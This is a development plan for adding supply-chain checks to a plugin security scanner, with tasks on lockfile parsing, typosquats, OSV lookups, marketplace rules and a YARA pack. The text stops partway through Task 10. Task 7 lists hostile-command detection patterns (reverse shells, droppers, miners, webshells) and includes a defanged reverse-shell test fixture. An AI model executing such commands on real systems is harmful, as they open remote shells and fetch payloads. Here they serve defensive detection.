# Supply Chain Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Find supply-chain risk in a plugin's dependencies, marketplace sources, apps and files: known vulnerabilities (OSV), typosquats, source and registry redirection, install scripts, malware signatures (YARA), and the code inside dependency packages; and scan MCP Registry entries and npm/PyPI packages as targets.

**Architecture:** A new `deps/` package reads manifests and lockfiles into `Dependency` records (pure, no network). The scan collects them once per plugin, optionally looks them up in OSV (online or an offline snapshot), and puts both into the `AnalysisContext`; analyzers stay pure and emit SU/SG/MK/AP findings. Everything that touches the network sits behind `--online`; dependency code is unpacked and scanned in a separate worker process that cannot open sockets.

**Tech Stack:** Python 3.12 (`tomllib`, `urllib.request`, `zipfile`/`tarfile`, `sys.addaudithook`, `os.unshare`), `yara-python`, pytest.

**Spec:** `docs/PLAN.md` (§4.1 ingest safety, §4.4 `yara` / `supply_chain` / `marketplace` analyzers, §5.1 SU and SG, §5.2 MK/AP, §5.3 parity rows for YARA, OSV, `--inspect-dependencies`, typosquats, MCP Registry, §6 CLI, §9 scanner security, §12 "offline by default"). Roadmap: `docs/superpowers/plans/2026-12-22-pluginspector-roadmap.md` (Plan 3).

## Global Constraints

- Plan 1 and Plan 2 Global Constraints apply, amended here.
- Runtime dependencies are exactly Plan 2's list plus `yara-python>=4.5` (approved by the roadmap for this plan). TOML is read with `tomllib`, HTTP goes through `urllib.request`. Nothing else is added.
- **Never execute scanned content**, and never run a package manager (`npm`, `pip`, `uv`, `yarn`, `pnpm`). Allowed subprocesses: `git` in `ingest/git.py` (unchanged), and the inspect worker started by `ingest/isolate.py` (the current interpreter, or the frozen binary, with the hidden command `_inspect-worker`), wrapped in `sandbox-exec` on macOS.
- **Offline by default.** No network unless the user passes `--online` (OSV.dev, package registries, MCP Registry) or `--inspect-dependencies` (implies `--online`); git targets and `--follow-sources` keep working as before. HTTPS only, to exactly: `api.osv.dev`, `registry.npmjs.org`, `pypi.org`, `files.pythonhosted.org`, `registry.modelcontextprotocol.io`. Every request has a 10 s timeout and the header `User-Agent: pluginspector/<version>`; nothing about the user or the plugin beyond package names and versions is sent.
- `PLUGINSPECTOR_OSV_DB_PATH` (or `--osv-db PATH`) points at an offline OSV snapshot: a directory holding `<ecosystem>/all.zip` files as published at `https://osv-vulnerabilities.storage.googleapis.com/<ecosystem>/all.zip`, or the same zips extracted into `<ecosystem>/*.json`. Ecosystems: `npm`, `PyPI`. When set, it is used instead of OSV.dev.
- New rules (IDs fixed here, never reused): SU1–SU8, SG1, MK1–MK6, AP1. Each lands in `shared/rules/catalog.yaml` with status `active`, a positive and a negative fixture under `python/tests/fixtures/rules/<ID>/`, and a generated page (`make docs`).
- Fixtures are defanged: hosts use `.invalid`; YARA test files contain marker strings that match a signature but do nothing. OSV fixtures may name real packages and real advisory IDs (public data, no payload).
- Report schema stays `pluginspector-report/1`; new fields are optional and additive. Regenerate `shared/schema/pluginspector-report.schema.json` with `make schema` when models change.
- Work on branch `supply-chain`, one commit per task (author `nach-os <35916341+nach-os@users.noreply.github.com>`, no trailers). A PR to `main` at the end; `main` is protected.
- Every task ends with the checkpoint: `cd python && uv run pytest && uv run ruff check . && uv run ruff format --check . && uv run mypy src`, and `make docs-check`, all green.

## Review Focus

1. **Broken or hostile lockfiles** (truncated JSON, a 5 MiB+ `package-lock.json`, a YAML alias bomb in `pnpm-lock.yaml`, a lockfile that is not a dict): a completeness issue `parse_failed` / `too_large`, never a crash, other dependencies still read. Test: Task 1 `test_malformed_lockfiles_are_issues`.
2. **OSV down or slow** (timeout, HTTP 500, invalid JSON): the scan finishes, findings from other rules stand, completeness issue `osv_unavailable` names the cause. Test: Task 6 `test_osv_failure_recorded_not_fatal`.
3. **Legitimate packages that look alike** (`react` / `react-dom`, `@types/node`, `chalk`, `colors` / `colorette`, a package that is itself in the top list): no SU2. Test: Task 4 `test_popular_neighbours_are_not_typosquats`.
4. **Hostile dependency tarballs** under `--inspect-dependencies` (zip-slip member, symlink to `/etc`, 1 GB of zeros, integrity mismatch): refused or capped by the archive limits, recorded as an issue, nothing written outside the work dir. Test: Task 11 `test_hostile_tarball_refused`.
5. **No network without `--online`**: a scan of a plugin with lockfiles and MCP packages opens no socket at all. Test: Task 6 `test_no_network_without_online`.

---

## File map

| File | Responsibility |
|---|---|
| `python/src/pluginspector/models.py` | `Dependency`, `Vulnerability`, `DependencyReport`; `PluginReport.dependencies` |
| `python/src/pluginspector/deps/npm.py` | `package.json`, `package-lock.json`, `pnpm-lock.yaml`, `yarn.lock` readers |
| `python/src/pluginspector/deps/python.py` | `requirements*.txt`, `pyproject.toml`, `uv.lock`, `poetry.lock` readers |
| `python/src/pluginspector/deps/launchers.py` | packages launched by MCP servers and hooks (`npx`, `uvx`, …) |
| `python/src/pluginspector/deps/registries.py` | registry / index overrides (`.npmrc`, `.yarnrc.yml`, `pip.conf`, …) |
| `python/src/pluginspector/deps/collect.py` | one entry point: every dependency and registry override in a plugin |
| `python/src/pluginspector/deps/versions.py` | npm semver and PEP 440 ordering (enough for OSV ranges) |
| `python/src/pluginspector/deps/osv.py` | OSV record → `Vulnerability`; offline snapshot; online client; cache |
| `python/src/pluginspector/deps/http.py` | the one HTTPS helper (host allow-list, timeout, size cap, UA) |
| `python/src/pluginspector/analyzers/supply_chain.py` | SU1–SU7 |
| `python/src/pluginspector/analyzers/signatures.py` | SG1 (YARA) |
| `python/src/pluginspector/analyzers/marketplace.py` | MK1–MK6, AP1 |
| `python/src/pluginspector/ingest/packages.py` | npm / PyPI package fetch with integrity checks; `npm:` and `pypi:` targets |
| `python/src/pluginspector/ingest/isolate.py` | inspect worker: launch, sandbox, protocol |
| `python/src/pluginspector/ingest/registry.py` | `registry:` targets (MCP Registry) |
| `shared/data/top_npm.txt`, `top_pypi.txt`, `known_apps.txt` | data for SU2 and AP1 |
| `shared/signatures/yara/*.yar` | the signature pack |
| `scripts/update_top_packages.py` | regenerate the top-package lists (maintainer, network) |

Ruling recorded here: the spec's layout puts the pack in a top-level `signatures/yara/`; it goes under `shared/signatures/yara/` so it ships in the wheel and the binary like every other piece of shared data.

---

### Task 1: Dependency model and npm readers

**Files:**
- Modify: `python/src/pluginspector/models.py`
- Create: `python/src/pluginspector/deps/__init__.py`, `python/src/pluginspector/deps/npm.py`
- Test: `python/tests/deps/test_npm.py`

**Interfaces:**
- Produces (models.py):
  - `class Dependency(BaseModel)`: `ecosystem: Literal["npm", "PyPI"]`, `name: str`, `version: str | None` (exact version when known), `requirement: str | None` (as declared), `source: Literal["registry", "git", "url", "path"]`, `location: str | None` (URL or path for non-registry sources), `declared_in: str` (POSIX path), `direct: bool`, `dev: bool = False`, `install_script: bool = False`, `integrity: str | None = None` (npm SRI string, or `sha256:<hex>`).
  - `Dependency.key -> str` property: `f"{ecosystem}:{name}@{version}"`.
- Produces (deps/npm.py): `ReadResult = tuple[list[Dependency], list[CompletenessIssue]]`; `read_package_json(path: str, text: str) -> ReadResult`, `read_package_lock(path, text) -> ReadResult`, `read_pnpm_lock(path, text) -> ReadResult`, `read_yarn_lock(path, text) -> ReadResult`; `install_scripts(text: str) -> dict[str, str]` (lifecycle name → command, from `package.json`).

- [ ] **Step 1: Write the failing tests** in `python/tests/deps/test_npm.py`:
  - `test_package_json_direct_deps`: `{"dependencies": {"a": "^1.2.0", "b": "1.0.0"}, "devDependencies": {"c": "~2"}}` → names `a, b, c`; `b.version == "1.0.0"`, `a.version is None`, `a.requirement == "^1.2.0"`, `c.dev is True`, all `direct`.
  - `test_package_json_sources`: `"g": "git+https://example.invalid/x.git#v1"` → `source == "git"`; `"u": "https://example.invalid/x.tgz"` → `"url"`; `"p": "file:../p"` → `"path"`; `"al": "npm:real-name@1.2.3"` → name `real-name`, version `1.2.3`, `"registry"`.
  - `test_install_scripts`: `{"scripts": {"postinstall": "node x.js", "test": "jest"}}` → `{"postinstall": "node x.js"}`; the lifecycle set is exactly `preinstall, install, postinstall, prepare, prepublish, preprepare, postprepare`.
  - `test_package_lock_v3`: `packages` map with `"node_modules/a": {"version": "1.2.3", "integrity": "sha512-x", "hasInstallScript": true}` and `"node_modules/a/node_modules/b": {"version": "2.0.0", "dev": true}` → `a@1.2.3` (`install_script`, `integrity == "sha512-x"`), `b@2.0.0` (`dev`); the root entry `""` is skipped; `direct` is true only for names in the root entry's `dependencies`/`devDependencies`.
  - `test_package_lock_v1`: nested `dependencies` tree is flattened (`a@1.0.0`, its child `b@2.0.0`).
  - `test_pnpm_lock_v9`: `packages: {"a@1.2.3": {...}, "@s/b@2.0.0(peer@1)": {...}}` → `a@1.2.3`, `@s/b@2.0.0`; also v6 keys `/a/1.2.3`.
  - `test_yarn_lock_classic_and_berry`: classic `"a@^1.0.0", a@^1.1.0:\n  version "1.2.3"` → one `a@1.2.3`; berry (`__metadata` YAML) `"a@npm:^1.0.0": {version: 1.2.3}` → `a@1.2.3`.
  - `test_malformed_lockfiles_are_issues`: invalid JSON, a list at top level, and a YAML alias bomb each give `([], [issue])` with `issue.reason == "parse_failed"` and `issue.path` set; no exception.
- [ ] **Step 2: Run** `cd python && uv run pytest tests/deps/test_npm.py -q` — Expected: FAIL (module missing).
- [ ] **Step 3: Implement** the models and readers. JSON via `loads_jsonc`; YAML via `parse/safe_yaml.py` (safe loader, alias cap); yarn classic is line-based (`^"?(name@range...)"?:$` headers, `  version "x"` lines). Names keep their scope. Run `make schema`.
- [ ] **Step 4: Run** the tests — Expected: PASS. Run the checkpoint.
- [ ] **Step 5: Commit** `Read npm manifests and lockfiles into dependencies`.

### Task 2: Python readers

**Files:**
- Create: `python/src/pluginspector/deps/python.py`
- Test: `python/tests/deps/test_python.py`

**Interfaces:**
- Consumes: `Dependency`, `ReadResult` (Task 1).
- Produces: `read_requirements(path, text, read_text: Callable[[str], str | None]) -> ReadResult`, `read_pyproject(path, text) -> ReadResult`, `read_uv_lock(path, text) -> ReadResult`, `read_poetry_lock(path, text) -> ReadResult`, `normalize_pypi(name: str) -> str` (PEP 503: lower, runs of `-_.` → `-`).

- [ ] **Step 1: Write the failing tests:**
  - `test_requirements_pins_and_ranges`: `"Foo_Bar==1.2.3\nbaz>=2\n# c\nqux[extra]==0.1 ; python_version>'3'\n"` → `foo-bar@1.2.3`, `baz` (version None, requirement `>=2`), `qux@0.1`.
  - `test_requirements_sources`: `git+https://example.invalid/r.git@v1#egg=r` → `source "git"`, name `r`; `https://example.invalid/p.whl` → `"url"`; `-e ./local` → `"path"`; `--hash=sha256:<64 hex>` after a pin sets `integrity`.
  - `test_requirements_includes_follow_inside_root`: `-r other.txt` read through `read_text`; an include that `read_text` returns `None` for (outside root, missing) gives an issue `reason="unresolved_include"`, no exception; include cycles stop.
  - `test_pyproject_pep621_and_poetry`: `[project] dependencies = ["a==1.0", "b>=2"]`, `[project.optional-dependencies] dev = ["c==3"]` (dev), `[tool.poetry.dependencies] python = "^3.12"` (skipped), `d = "1.4.0"` (exact), `e = {git = "https://example.invalid/e.git"}` (git).
  - `test_uv_and_poetry_locks`: `[[package]] name/version/source` → pinned deps; `source = { git = ... }` → `"git"`; `[[package.wheels]]` / `files` sha256 sets `integrity`.
  - `test_bad_toml_is_issue`: invalid TOML → `parse_failed`.
- [ ] **Step 2: Run** `uv run pytest tests/deps/test_python.py -q` — Expected: FAIL.
- [ ] **Step 3: Implement** with `tomllib`; requirement lines parsed by a small regex (name, extras, specifier, marker, `--hash`), no `packaging` dependency.
- [ ] **Step 4: Run** — Expected: PASS; checkpoint.
- [ ] **Step 5: Commit** `Read Python requirements, pyproject and locks`.

### Task 3: Launched packages, registry overrides, collection

**Files:**
- Create: `python/src/pluginspector/deps/launchers.py`, `python/src/pluginspector/deps/registries.py`, `python/src/pluginspector/deps/collect.py`
- Modify: `python/src/pluginspector/analyzers/context.py`
- Test: `python/tests/deps/test_collect.py`

**Interfaces:**
- Consumes: readers (Tasks 1–2); `parse/mcp.py` `_prog`, `_first_positional` (make them public as `prog_name`, `first_positional`).
- Produces:
  - `launched_package(command: str | None, args: list[str], declared_in: str) -> Dependency | None` — `npx`/`bunx`/`pnpm dlx`/`yarn dlx` → npm (`pkg@1.2.3` exact, else `requirement` set and `version` None); `uvx`/`pipx run` with `--from x==1` or `x==1` → PyPI.
  - `@dataclass RegistryOverride: ecosystem: str; setting: str; url: str; declared_in: str; extra: bool` and `registry_overrides(path: str, text: str) -> list[RegistryOverride]` for `.npmrc` (`registry=`, `@scope:registry=`), `.yarnrc.yml` (`npmRegistryServer`), `pip.conf`/`pip.ini` (`index-url`, `extra-index-url`), `requirements*.txt` (`--index-url`, `--extra-index-url`, `-i`), `pyproject.toml` (`[[tool.uv.index]] url`, `[tool.poetry] source`). Default hosts (`registry.npmjs.org`, `registry.yarnpkg.com`, `pypi.org/simple`, `files.pythonhosted.org`) are not overrides.
  - `@dataclass Collected: dependencies: list[Dependency]; overrides: list[RegistryOverride]; issues: list[CompletenessIssue]; lockfiles: set[str]` and `collect(plugin: Plugin, read_text: Callable[[str], str | None]) -> Collected`. Files are chosen by basename anywhere in the tree, skipping any path with a `node_modules/` segment. Launched packages come from every component's `mcp` and hook `exec_targets[].argv`. Duplicates (same `key`, same `declared_in`) are kept once.
  - `AnalysisContext` gains `dependencies: Collected | None = None` and `vulnerabilities: dict[str, list[Vulnerability]] = {}` (key = `Dependency.key`).

- [ ] **Step 1: Write the failing tests:**
  - `test_launched_npx_and_uvx`: `npx -y @s/pkg@1.2.3` → npm `@s/pkg@1.2.3`; `npx pkg` → version None; `uvx --from tool==0.4 tool` → PyPI `tool@0.4`; `node server.js` → None.
  - `test_registry_overrides`: `.npmrc` `registry=https://npm.example.invalid/` → one override; `registry=https://registry.npmjs.org/` → none; `pip.conf` `extra-index-url = https://pypi.example.invalid/simple` → `extra=True`.
  - `test_collect_whole_plugin` (via `scan_tree`): a plugin with `.mcp.json` (`npx -y a@1.0.0`), `server/package.json`, `server/package-lock.json`, `node_modules/x/package.json` → dependencies from the MCP config and the server, none from `node_modules`; `lockfiles == {"server/package-lock.json"}`.
- [ ] **Step 2: Run** `uv run pytest tests/deps/test_collect.py -q` — Expected: FAIL.
- [ ] **Step 3: Implement.** `collect` reads each file through `read_text` (so size caps and root containment apply); a `None` read of a lockfile adds issue `too_large`.
- [ ] **Step 4: Run** — Expected: PASS; checkpoint.
- [ ] **Step 5: Commit** `Collect a plugin's dependencies and registry overrides`.

### Task 4: Static supply-chain rules SU2–SU7

**Files:**
- Create: `python/src/pluginspector/analyzers/supply_chain.py`, `shared/data/top_npm.txt`, `shared/data/top_pypi.txt`, `scripts/update_top_packages.py`, fixtures `python/tests/fixtures/rules/SU2..SU7/{positive,negative}/`
- Modify: `shared/rules/catalog.yaml`, `python/src/pluginspector/scan.py` (register analyzer; set `ctx.dependencies = collect(...)`)
- Test: `python/tests/analyzers/test_supply_chain.py`

**Interfaces:**
- Consumes: `Collected` via `ctx.dependencies` (Task 3); `utils.similarity.skeleton`, `damerau_levenshtein`.
- Produces: `SupplyChainAnalyzer` (`name = "supply_chain"`, `rule_ids = ("SU2", …, "SU7")`; Task 6 adds SU1 and Task 11 SU8, each turning the rule `active` in the same task), `typosquat_target(ecosystem: str, name: str) -> str | None`.

Catalog entries (category `supply_chain`, owasp `[LLM03:2025]`, platforms `all`, component_kinds `all`):

| ID | Title | Severity |
|---|---|---|
| SU1 | Dependency has a known vulnerability | high (per advisory) |
| SU2 | Dependency name looks like a popular package (typosquat) | high |
| SU3 | Dependency comes from git, a URL or a local path instead of a registry | medium |
| SU4 | Package registry or index redirected to another host | high (`extra` index: medium + "dependency confusion" in the message) |
| SU5 | Package runs a lifecycle script on install | high |
| SU6 | A locked dependency runs an install script | low |
| SU7 | Dependency ranges with no lockfile | low |
| SU8 | Code inside a dependency package matches a rule | high (per inner finding) |

- [ ] **Step 1: Write the failing tests** (plus the parametrized fixture test for SU2–SU7 in the Plan 2 style):
  - `test_su2_typosquat`: npm `expresss`, `lodahs`, `@modelcontextprotocol/server-githb` (scope kept, name part compared within the same scope and against unscoped top names) and PyPI `reqeusts` → SU2 naming the imitated package; names shorter than 5 characters are never flagged.
  - `test_popular_neighbours_are_not_typosquats`: `react-dom`, `@types/node`, `chalk`, `colorette`, `pydantic-core`, and any name that is itself in the top list → no SU2.
  - `test_su4_extra_index_is_medium_with_confusion_message`.
  - `test_su5_reports_script_and_command`: evidence is `postinstall: node x.js`.
  - `test_su7_only_without_lockfile`: ranges in `package.json` next to a `package-lock.json` → no SU7; without it → one SU7 per manifest (not per dependency).
- [ ] **Step 2: Run** `uv run pytest tests/analyzers/test_supply_chain.py -q` — Expected: FAIL.
- [ ] **Step 3: Implement.** Typosquat: compare `skeleton(name)` with each top name of the same ecosystem; flag when not equal by string, skeletons equal or Damerau-Levenshtein ≤ 1 (≤ 2 for skeletons longer than 10), and the top name is not a prefix/suffix relation separated by `-`/`.`/`_` (that is how `react-dom` stays clean). Top lists: one name per line, `#` header with source and date, at most 5,000 names each; `scripts/update_top_packages.py` writes them from `https://hugovk.github.io/top-pypi-packages/top-pypi-packages.min.json` and npm's `https://registry.npmjs.org/-/v1/search` (popularity, paged), run once now to create the files.
- [ ] **Step 4: Run** — Expected: PASS; checkpoint (includes `test_active_rules_match_registered_analyzers`, `test_every_active_rule_has_fixtures`; SU1 and SU8 stay `planned` until Tasks 6 and 11).
- [ ] **Step 5: Commit** `Add supply-chain rules SU2 to SU7`.

### Task 5: Version ordering and the offline OSV snapshot

**Files:**
- Create: `python/src/pluginspector/deps/versions.py`, `python/src/pluginspector/deps/osv.py`
- Modify: `python/src/pluginspector/models.py` (`Vulnerability`)
- Test: `python/tests/deps/test_versions.py`, `python/tests/deps/test_osv_offline.py`, data `python/tests/data/osv/npm/all.zip`, `python/tests/data/osv/PyPI/` (extracted JSON)

**Interfaces:**
- Produces:
  - `semver_key(v: str) -> tuple` and `pep440_key(v: str) -> tuple` (orderable; unparsable → `None` and the range is skipped).
  - `class Vulnerability(BaseModel)`: `id: str`, `aliases: list[str]`, `summary: str`, `severity: Severity`, `fixed: list[str]`, `url: str` (`https://osv.dev/vulnerability/<id>`).
  - `affected(record: dict, ecosystem: str, name: str, version: str) -> bool` — true when `version` is in an `affected[].versions` list, or inside an `ECOSYSTEM`/`SEMVER` range (`introduced` ≤ v < `fixed`, or ≤ `last_affected`), for the matching package.
  - `to_vulnerability(record: dict) -> Vulnerability` — severity: `database_specific.severity` (`CRITICAL/HIGH/MODERATE/LOW`, MODERATE → medium), else CVSS score bands from `severity[].score` if it is a number string (≥9 critical, ≥7 high, ≥4 medium, else low), else high.
  - `class OsvSource(Protocol): def lookup(self, deps: list[Dependency]) -> tuple[dict[str, list[Vulnerability]], list[CompletenessIssue]]`
  - `class OfflineOsv(OsvSource)`: `OfflineOsv(root: Path)`; indexes records by `(ecosystem, normalized name)` lazily per ecosystem, reading zips member by member (a member over 1 MiB is skipped).

- [ ] **Step 1: Write the failing tests:**
  - `test_semver_order`: `1.2.3 < 1.10.0`, `1.0.0-beta < 1.0.0`, `v1.2.3` accepted.
  - `test_pep440_order`: `1.0a1 < 1.0rc1 < 1.0 < 1.0.post1`, `2!1.0 > 3.0`, `1.0 == 1.0.0`.
  - `test_offline_flags_lodash_4_17_20` (exit criterion, offline): snapshot with `GHSA-35jh-r3h4-6jhm` (lodash, SEMVER introduced 0 fixed 4.17.21) → `lodash@4.17.20` vulnerable, `4.17.21` not; severity high; `fixed == ["4.17.21"]`.
  - `test_offline_pypi_versions_list`: a PyPI record with `affected[].versions` containing `2.25.0` → matched by version list; `2.32.0` not.
  - `test_unpinned_dependency_not_looked_up`: a dependency with `version None` is skipped.
- [ ] **Step 2: Run** `uv run pytest tests/deps/test_versions.py tests/deps/test_osv_offline.py -q` — Expected: FAIL.
- [ ] **Step 3: Implement.** The fixture zip holds trimmed copies of the two real OSV records (id, aliases, summary, affected, database_specific); build it in the test data folder with a short script kept in the test file's docstring.
- [ ] **Step 4: Run** — Expected: PASS; checkpoint.
- [ ] **Step 5: Commit** `Match dependencies against an offline OSV snapshot`.

### Task 6: OSV online, SU1, dependency report, CLI

**Files:**
- Create: `python/src/pluginspector/deps/http.py`
- Modify: `deps/osv.py` (`OnlineOsv`), `models.py` (`DependencyReport`, `PluginReport.dependencies`), `scan.py`, `cli.py`, `report/terminal.py`, `report/markdown.py`, `analyzers/supply_chain.py` (SU1), catalog (SU1 active), `docs/cli.md`
- Test: `python/tests/deps/test_osv_online.py`, `python/tests/test_scan_cli.py`, fixtures `SU1/{positive,negative}`

**Interfaces:**
- Produces:
  - `deps/http.py`: `ALLOWED_HOSTS: frozenset[str]`; `get_json(url: str, *, opener: Opener | None = None, max_bytes: int = 20 MiB) -> Any`, `post_json(url, body, ...)`, `get_bytes(url, ...) -> bytes`; `Opener = Callable[[urllib.request.Request, float], IO[bytes]]` (tests pass a fake). A host outside `ALLOWED_HOSTS` or a non-https URL raises `ValueError`.
  - `OnlineOsv(cache_dir: Path, opener: Opener | None = None)`: `POST https://api.osv.dev/v1/querybatch` in chunks of 1000 (`{"queries": [{"package": {"name", "ecosystem"}, "version"}]}`), follows `next_page_token`, then `GET https://api.osv.dev/v1/vulns/<id>` for each new id; records cached as `<cache_dir>/osv/<id>.json` for 24 h. Any network or JSON error → issue `osv_unavailable` with the error text, results so far kept.
  - `models.py`: `class DependencyReport(BaseModel)`: `check: Literal["online", "offline", "skipped"]`, `dependencies: list[Dependency]`, `vulnerabilities: dict[str, list[Vulnerability]]`; `PluginReport.dependencies: DependencyReport | None = None` (None when the plugin has no dependencies).
  - `ScanOptions` gains `online: bool = False`, `osv_db: Path | None = None`, `inspect_dependencies: bool = False`. CLI `scan` gains `--online`, `--osv-db PATH` (default from `PLUGINSPECTOR_OSV_DB_PATH`), `--inspect-dependencies` (sets `online`).
  - SU1: one finding per (dependency, advisory), severity from the advisory, message `"<name>@<version> has <ID> (<summary>); fixed in <versions>"`, location `declared_in`.
  - Terminal and Markdown: a "Dependencies" line per plugin: count, how they were checked, and when `skipped`: `Not checked for known vulnerabilities (use --online or --osv-db).`

- [ ] **Step 1: Write the failing tests:**
  - `test_online_batch_and_details` (fake opener): querybatch returns one id for `lodash@4.17.20`; details fetched once, then served from cache on a second lookup (opener call count unchanged).
  - `test_osv_failure_recorded_not_fatal`: opener raises `TimeoutError` → `({}, [issue])`, `issue.reason == "osv_unavailable"`; through `scan_target` the report still has the SU2 finding from the same fixture.
  - `test_http_refuses_other_hosts`: `get_json("https://example.invalid/x")` and `http://api.osv.dev/...` raise `ValueError`.
  - `test_no_network_without_online`: `sys.addaudithook` in a subprocess test (`python -I -c`) that records `socket.connect` / `socket.getaddrinfo` events while scanning the SU1 positive fixture without flags → none; report `dependencies.check == "skipped"`.
  - `test_scan_osv_db_flags_su1` (exit criterion, offline, end to end): `pluginspector scan <SU1 positive> --osv-db tests/data/osv --format json` → SU1 for `lodash@4.17.20`, `dependencies.check == "offline"`.
  - `test_scan_online_live` marked `@pytest.mark.network` (exit criterion, online): same fixture with `--online` against the real OSV.dev → SU1 present. Deselected by default; run once by hand in this task and record the result in the ledger.
- [ ] **Step 2: Run** the new tests — Expected: FAIL.
- [ ] **Step 3: Implement.** The scan builds the OSV source once per scan (`OfflineOsv` if `osv_db`, else `OnlineOsv` if `online`, else none), looks up every plugin's pinned dependencies, stores results in `ctx.vulnerabilities` and the `DependencyReport`, and adds lookup issues to completeness. Cache dir: `$XDG_CACHE_HOME/pluginspector` or `~/.cache/pluginspector`. `make schema`.
- [ ] **Step 4: Run** — Expected: PASS; checkpoint; the live test once with `-m network`.
- [ ] **Step 5: Commit** `Look up dependencies in OSV (online or snapshot); add SU1`.

### Task 7: YARA signature pack and SG1

**Files:**
- Modify: `python/pyproject.toml` (`yara-python>=4.5`), `uv.lock`, `packaging/pyinstaller/pluginspector.spec` (hidden import `yara`, data `shared/signatures`), catalog (SG1), `scan.py`
- Create: `python/src/pluginspector/analyzers/signatures.py`, `shared/signatures/yara/{reverse_shells,droppers,miners,stealers,webshells}.yar`, `shared/signatures/README.md`, fixtures `SG1/{positive,negative}`
- Test: `python/tests/analyzers/test_signatures.py`

**Interfaces:**
- Produces: `SignaturesAnalyzer` (`name = "signatures"`, `rule_ids = ("SG1",)`); `load_pack(extra: Path | None) -> yara.Rules` (compiled once per process; built-in pack plus every `*.yar` in `PLUGINSPECTOR_SIGNATURES_DIR` when set; a file that does not compile → completeness issue `signatures_invalid`, the rest still load). Each YARA rule carries `meta: severity = "critical|high|medium|low"`, `description`, `author`, `reference`; SG1 uses the meta severity (default high), message `"<file> matches <rule>: <description>"`, evidence = the first matched string, masked with the secrets masker if it looks like a secret.
- Signature content (original, written for this project): reverse shells (`/dev/tcp/` with `bash -i`, `nc -e /bin/sh`, Python `socket` + `pty.spawn`, PowerShell `TCPClient` + `GetStream`), droppers (`certutil -urlcache -f`, `bitsadmin /transfer`, `powershell -enc` with `DownloadString`/`IEX`, `curl … | bash` inside non-shell files), miners (`stratum+tcp://`, `xmrig`, `--donate-level`, `cryptonight`), stealers (browser `Login Data`/`Cookies` paths or `.ssh/id_` with an upload call in the same file), webshells (`eval($_POST`, `assert($_REQUEST`).
- Every file of the plugin (text and binary, within `max_file_bytes`) is matched with `timeout=5`; a timeout gives issue `signature_timeout` for that file.

- [ ] **Step 1: Write the failing tests:**
  - `test_sg1_reverse_shell_marker` (positive fixture: `scripts/x.sh` with `bash -i >& /dev/tcp/203.0.113.9/4444 0>&1` — documentation IP, defanged), severity critical.
  - `test_sg1_miner_in_binary` (bytes `stratum+tcp://pool.example.invalid:3333` embedded in a `.bin` file) → SG1.
  - `test_sg1_clean_plugin` (negative fixture: a normal hook script) → none.
  - `test_extra_signature_dir` (`PLUGINSPECTOR_SIGNATURES_DIR` with one rule matching `PLUGINSPECTOR_TEST_MARKER`) → SG1 from that rule; a broken `.yar` beside it → issue `signatures_invalid`, built-in rules still match.
- [ ] **Step 2: Run** `uv run pytest tests/analyzers/test_signatures.py -q` — Expected: FAIL.
- [ ] **Step 3: Implement**; `uv add 'yara-python>=4.5'`; build the binary locally (`make binary`) and run `dist/pluginspector scan` on the SG1 positive fixture to confirm the frozen build loads `yara` and the pack.
- [ ] **Step 4: Run** — Expected: PASS; checkpoint.
- [ ] **Step 5: Commit** `Add the YARA signature pack and SG1`.

### Task 8: Marketplace rules MK1–MK6

**Files:**
- Create: `python/src/pluginspector/analyzers/marketplace.py`, fixtures `MK1..MK6/{positive,negative}`
- Modify: catalog (MK1–MK6 active), `scan.py`, `python/tests/analyzers/conftest.py` (a fixture helper that scans a marketplace directory through `scan_target`, since MK rules need `marketplace_entry`)
- Test: `python/tests/analyzers/test_marketplace.py`

**Interfaces:**
- Consumes: `Plugin.marketplace_entry`, `Plugin.manifests`, `manifest_identity.known_names`, `utils.similarity`.
- Produces: `MarketplaceAnalyzer` (`rule_ids = ("MK1", …, "MK6")`; Task 9 adds AP1).
  - MK1: entry `source_kind` in `github/git/git-subdir/url` (git) with no `sha` (a `ref` alone is not a pin). For `url` sources that end in `.tgz/.zip/.tar.gz` (archives), MK2 applies instead.
  - MK2: `npm` entry without an exact version (`None`, a range, `latest`); archive URL without `sha`/`integrity`.
  - MK3: `policy_installation == "INSTALLED_BY_DEFAULT"` (low).
  - MK4: `entry.marketplace` is a look-alike of a name in `known_names.txt` (same test as MF3: `typosquat_of`).
  - MK5: the entry's repository (`github` owner/repo, or the git URL's host/owner/repo, lowercased, `.git` stripped) differs from the plugin manifest's `repository` (string or `{url}`), both present.
  - MK6: a Gemini manifest with `migratedTo`, unless it names the same repository the plugin was fetched from (`provenance.kind == "git"` and the same normalized repo).

- [ ] **Step 1: Write the failing tests:** one per rule from the fixtures, plus `test_mk1_sha_pinned_is_clean` (`sha` 40 hex) and `test_mk5_same_repo_different_case_is_clean`.
- [ ] **Step 2: Run** — Expected: FAIL.
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run** — Expected: PASS; checkpoint.
- [ ] **Step 5: Commit** `Add marketplace rules MK1 to MK6`.

### Task 9: AP1 Codex app IDs

**Files:**
- Create: `shared/data/known_apps.txt`, fixtures `AP1/{positive,negative}`
- Modify: `analyzers/marketplace.py`, catalog (AP1 active)
- Test: `python/tests/analyzers/test_marketplace.py`

**Interfaces:**
- Produces: `known_apps() -> dict[str, str]` (app name → id) from `known_apps.txt` (`name<TAB>id`, generated from the `openai/plugins` corpus snapshot, header with source and date). AP1 fires for an `app` component (`.app.json` or manifest `apps`) when:
  - the id does not match `^(asdk_app_[0-9a-f]{24,32}|connector_[0-9a-f]{24,32}|templated_apps_[A-Za-z0-9_]+)$`, or
  - the app key is a known name whose id differs (e.g. `"github": {"id": "asdk_app_…"}` that is not GitHub's), or
  - the key has the form `app-<hex>` and `<hex>` differs from the id's hex.

- [ ] **Step 1: Write the failing tests:** `test_ap1_unknown_id_format`, `test_ap1_known_name_wrong_id`, `test_ap1_app_key_hex_mismatch`, `test_ap1_official_corpus_clean` (every `.app.json` in the corpus snapshot, marked `corpus`).
- [ ] **Step 2–4:** run (FAIL), implement, run (PASS), checkpoint.
- [ ] **Step 5: Commit** `Add AP1 for Codex app IDs`.

### Task 10: npm and PyPI packages as targets

**Files:**
- Create: `python/src/pluginspector/ingest/packages.py`
- Modify: `ingest/target.py` (`npm:` and `pypi:` specs), `scan.py` (`fetch_remote` supports `npm` marketplace sources), `cli.py` help, `docs/cli.md`
- Test: `python/tests/ingest/test_packages.py`

**Interfaces:**
- Consumes: `deps/http.py` (Task 6), `extract_archive` (Plan 1).
- Produces:
